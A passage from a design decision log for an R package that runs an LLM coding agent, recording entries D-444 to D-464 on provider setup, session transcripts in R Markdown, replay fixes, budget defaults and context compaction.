  `gptr_setup()`, `gptr_login()` or `gptr_env()`, or that sets a provider's key variable, gives the guide
  instead of "run it at the R prompt". The bridge's own instructions do not change.
- Contract-visible: 04 `gptr_mcp_serve()`.
- Tests: test-mcp-server.

## D-444 - A short name sets up its provider (2026-12-28)
- Rule: `gptr_setup("sonnet")`, a chat name without a slash, sets up the provider and proposes that model
  in the yes/no question, so it replaces no default unasked; without a person none is saved. `jev`,
  `emulate:<ref>` and `provider/model` name the model as before. A name that resolves to nothing, such as
  `claude`, gives a person the choice of providers; otherwise, or with `key` or `url` given, it is an error
  that ends "Run gptr_setup() to choose one."
- Amends: D-437.
- Contract-visible: 04 `gptr_setup()`.
- Tests: test-auth-setup.

## D-445 - `providers` merges by provider id (2026-12-28)
- Rule: `gptr_config(providers = list(vllm = ...))` replaces the entry of `vllm` in the scope and keeps the
  others, `list(vllm = NULL)` removes it and `providers = NULL` removes all. It replaced the whole list,
  which dropped the addresses that `gptr_setup()` had saved. The previous value returned has `NULL` for a
  provider that was not there, so passing it back restores the scope.
- Contract-visible: 04 `gptr_config()`.
- Tests: test-gptr-config.

## D-446 - Setup settles whether a model takes tools (2026-12-28)
- Rule: when `gptr_setup()` saves a default chat model whose `tool_call` is unknown (a listing without it, or
  a model written in on a local server such as vLLM), it asks "Does <model> support tool calls?" with yes as
  the default, which a script gets, and adds `list(id =, tool_call =)` to `providers.<id>.models` in the user
  settings. Without it such a model was sent no tools, so Peter could not run code.
- Amends: D-437; IC-74's rule that nothing grants tool calls to a local model unasked stays.
- Contract-visible: 04 `gptr_setup()`.
- Tests: test-auth-setup.

## D-451 - The folder question (2026-12-28)
- Rule: before the first run of a top-level session and before the first prompt of a console that
  does not read `.stdin`, a present person is asked once per project whether its sessions are kept
  in `.gptr/`; Enter is yes. Never in the home folder, at a file system root or in `tempdir()`. Yes
  creates `.gptr/` with `.gitignore` only, no is remembered (`workspace: false`, user-level project
  file). `workspace_create()` serves `gptr_init()` too, which adds a package source's
  `.Rbuildignore` line for the folder it was given and says so, instead of a second question.
- Amends: contract 6.2 (`gptr_init()` offered the line).
- Not asked for a named team or fan-out that opens a project's first session.
- Contract-visible: 04 section 6.2, 03 section 6.1.
- Tests: test-gptr-config.

## D-452 - The R Markdown record of a session (2026-12-28)
- Rule: `.gptr/transcripts/<stamp>_<id>.Rmd` equals `.gptr/sessions/<stamp>_<id>.jsonl` rendered
  (one test). The store writes it: whole when it creates or opens the session file and after a
  rewind that restored the workspace, appended to otherwise. A write that fails is a registry
  diagnostic, never an error, and the next entry writes the record whole. Rendering is in contract
  11.4.
- `{r, error=1}`, not `error=TRUE`: knitr's TRUE goes on to the code after the failure, which never
  ran (checked with knitr 1.52: a file was made).
- Code that timed out is shown with `eval=FALSE`, and a second chunk holds what completed, so a
  rerun neither hangs nor loses the objects.
- A chunk counts as undone by the rule of `ckpt_wanted()`: not on the path to the target of the last
  rewind that restored the workspace. What the workspace held when a chunk that stays ran is kept too,
  so a rerun may make an object more than the session had, not one less (120 random sequences of
  turns and rewinds, with and without compaction: the only other differences were in objects that
  `gptr_rewind()` said it had not restored).
- knitr's chunk references are off in the record: a string holding the line `<<unnamed-chunk-2>>`
  made the knit run half of another chunk as code.
- Limits: Quarto includes a file that the text names in a shortcode, also inside a string of a chunk,
  so the help says not to render a record with it. HTML in a prompt or an answer is HTML in the
  knitted page. knitr puts the working directory back after each chunk, `gptr_source()` does not.
- The `History:` line of a first message is written before the file is, so it names a record that a
  read-only `.gptr/transcripts/` then refuses. Later texts name none.
- Cost: 0.2 ms CPU per `r` call, 1% of a call of the fake provider (40 calls, 9 pairs with
  `transcript = "off"`: 142.0 against 140.5 ms on a loaded machine); 14 ms to write the whole record
  of 40 calls again.
- Contract-visible: 04 sections 4.6, 11.1 and 11.4; 03 section 3.2 (file table) and 6.1.
- Tests: test-session-record.

## D-453 - `!` lines and served R in the session file (2026-12-28)
- Rule: a console `!code` line is a `gptr.direct` entry; `!!code` keeps no output there, as it is
  kept from the model. A line typed before the first prompt enters after `gptr.frozen`, before the
  prompt. A served `r` call of a run is a `gptr.mcp_r` entry with or without a document, also when
  it failed before its first expression completed, and holds the text the model saw. Before, a
  console session on a CLI route held no R code at all.
- Amends: D-373.
- Left out: steps outside `r` on a CLI route (its own shell and file tools, gptr's served `write`
  and `edit`) are in no session file, so the record does not name them.
- Contract-visible: 04 section 4.6.
- Tests: test-session-record, test-mcp-recording.

## D-454 - No console transcript menu (2026-12-28)
- Rule: `transcript` defaults to `"file"`, the record of D-452. The question where to record the
  console, the `.R` file it made and the remembered target are gone: console turns are written as
  `peter()` calls only into a `gptr_doc()` binding or, with `"active-document"`, the IDE's document.
  `"ask"` stays valid and means `"file"`.
- Migration: `transcript.target` in the user-level project file is ignored, also as write consent.
- Amends: IC-49, IC-52 and cheat-sheet review R10 (`doc.site`).
- Contract-visible: 04 sections 7.0, 11.1, 11.2, 11.3, 11.5 and 15 (IC-52); 03 sections 6.1 and 6.9.
- Tests: test-doc-locate, test-doc-replay, test-doc-io, test-doc-blocks.

## D-455 - `gptr_source()` runs a session record (2026-12-28)
- Rule: contract 6.4. Knitting and `gptr_source()` make the same objects (one test for both). Before,
  an `.Rmd` was refused.
- New condition `record_chunk`. The record says ` (undone)` after a `write` or `edit` that was undone,
  so that it is not named as missing.
- Sub-agents: the design's record ran a nested `peter()` call again, which asked a model. The stored
  child session answers now, from a copy of its file: the original may be open in another process.
- `replay_mode()` is "replay" in the code of a record unless "live" is asked for, so that knitting one
  asks no System 1 model either.
- Left out: a team or fan-out in the session's code stops the run (`not_recorded`); a file the code
  changed with `peter$edit()` holds the edit already, so that call fails when the record runs again.
- Contract-visible: 04 sections 2.2, 6.4 and 11.4.
- Tests: test-session-record, test-doc-replay.

## D-456 - Looking back in the record (2026-12-28)
- Rule: `<environment>` names the session's record by its full path (`History:`), which holds after
  `setwd()`; the checkpoint names it again, and a session resumed after a restart is told once that
  its objects may be gone and which chunks made them. The agent searches the file with the tools it has; there is no new tool and no new sentence
  in the system prompt.
- The checkpoint gives the path instead of "the History file": a fork reuses the environment block of
  its source, whose record ends where the fork begins.
- The model is told with a queued `reminder` (contract 4.3), not a context block: a block with the
  same text would be dropped at the second restart.
- `read` and `grep` of a path in `tempdir()` are level 0, as `readLines()` of it was already. At
  level 1 plan mode refused the record of a session without a workspace, and manual mode asked.
- The budget of `<environment>` is 250 tokens (100): two temporary paths did not fit.
- Contract-visible: 04 section 6.5; 03 sections 5.1, 6.8.1, 12.1 and 12.2.
- Tests: test-session-record, test-tool-namespace.

## D-457 - Three replay repairs (2026-12-28)
- A replayed script that rewinds kept undoing: the undone block added no turn, so the
  `gptr_rewind()` after it undid the turn before, and wrote that into the script. Now the turns of
  the undone blocks count for that rewind, and a rewind of a replayed session in replay mode writes
  to no document. A first turn that was undone leaves the empty session, not `NULL`, for the rewind
  to work on.
- The block of a System 1 call is not replayed as a chat turn: when its model is unknown the call
  ends in `unknown_model`; it gave an empty session. The block is known by its summary line and by
  having no `session=`, which alone is not enough: the key is only recommended for chat blocks.
- `files=` in a block header names the files that `write` and `edit` made, which a replay names
  (`Not rebuilt: ...`). Blocks recorded before have none.
- Limit: a fork made from a turn that was undone later starts from what the script made, without it.
- Contract-visible: 04 sections 6.5, 7.6, 11.5 and 12.2.
- Tests: test-doc-replay.

## D-461 - No default limit on tokens or cost (2026-12-28)
- Rule: the setting `budget` holds no limit by default; `settings_core()` (`R/gptr-config.R`) is the
  one place that says so. A limit set for a project, a user, this R process or one call works as
  before, sub-agents, teams and the CLI flags included. `budget$runs` and `max_turns` stay.
- The claude route: a child process still serves one run and ends with it, now with or without a
  budget (`pcli_hook_end()`). D-101 let a child without budget flags live across runs. With no
  limit by default every session would have kept one: its watcher holds the session, which was then
  never collected, and a finished `peter()` call left a process until R ended.
- The CLI flags: `run_left()` gives the least of the run's `max_turns` and of every budget that
  applies (the call's, the settings', a root's), and the event `request_params` carries it as
  `budget`. So a call's own `budget` and `max_turns` reach `--max-turns`, `--max-budget-usd` and
  the codex step cap, as D-149 proposed; the plugin's own count of requests and cost is gone. One
  request on the claude route is a whole CLI run, which the 50 turns of a call now stop too.
- A cost limit from the settings is now always the person's own, so it also says once per call that
  a model without prices does not count toward it (`budget_unpriced()`). D-251 kept it silent.
- Amends: IC-66 (safe-11's ceiling of 2e6 tokens and 5 USD), D-025, D-101 item 1, D-149, D-251;
  contract 2.2, 8.5, 10.4.
- Tests: test-session-budget, test-gptr-config, test-cli-claude, test-cli-common.

## D-462 - Compaction starts at a share of the window or a number of tokens (2026-12-28)
- Rule: `compact_at` takes several numbers, `c(0.6, 200000)` by default. Each up to 1 is a share of
  the model's window, a larger one is tokens, and the earliest counts. `NULL`, `NA` and `Inf` are
  never. An unknown window counts as 200,000 tokens. `compact_threshold()` is the smaller of that and
  the room for the model's answer, so `Inf` still compacts where a known window is nearly full.
- Deleted: the 10% to 25% reserve, which 60% always precedes; the cold rule with
  `gptr.compact_cold_min`, `context_idle()` and the reason `"cold"`; the argument `idle_s` of the
  service `compact.should` and the `reason` attribute of its answer.
- A JSON array that mixes whole and other numbers is read as a numeric vector.
- The refusal of a model whose window the room for the answer fills, such as one of 16,384 tokens,
  no longer offers `tools = "minimal"`: that preset was refused too.
- Amends: D-067, D-250, D-298, IC-71; contract 3.1, 7.0, 7.7, 11.2; architecture 6.11.
- Tests: test-prompt-compact, test-prompt-sections, test-gptr-config, test-console-render.

## D-463 - A checkpoint request that fits, one recovery per request (2026-12-28)
- Rule: `compact_trim()` drops the oldest messages after the first from the checkpoint request until
  its calibrated estimate is below the target's window less the 2,048 tokens of the answer; no tool
  result is left without its call. A request the provider still rejects as too long is asked again
  over half the tokens just sent, until only the first message is left. A CLI model's request is
  never cut. The harness state (objects, files, the user's messages) still covers everything.
- A run recovers from an overflow once per request (`run_begin_request()`), not once per run; a
  second overflow of the same request still ends it (INFRA-26, R26).
- A rejected checkpoint request counts as zero tokens (`run_unbilled(msg, err)`), so the
  compaction's usage stays known.
- Amends: report 02 sections 2.8 to 2.9 (C-33), IC-74's sum of checkpoint usage; architecture 6.11.
- Tests: test-prompt-compact, test-agent-run.

## D-464 - The agent compacts with peter$compact(focus) (2026-12-28)
- Rule: the member sets the session's `compact_asked`; `run_compact_check()` takes it before the
  next request, with the reason `"manual"` and the focus, whatever the size of the conversation. The
  run goes on from the checkpoint. On a CLI route a run is one request, so it comes before the next
  prompt. On the other routes a run that stops first (`max_turns`, a budget, an abort) drops the
  request. In a sub-agent it compacts the sub-agent. Without a run it changes nothing and says so.
- Harmless: risk level 0, allowed in plan mode, never recorded.
- `compact_checkpoint()` yields a manual request too when a run asked for it (`compact_defer`).
- The `<r_session>` helpers line names it in one sentence of about 25 tokens.
- Contract-visible: 04 section 9.4, IC-48; 03 sections 4.2, 6.11, 7.3.
- Tests: test-prompt-compact, test-cli-claude, test-perm-classify, test-tool-namespace,
  test-northstar.
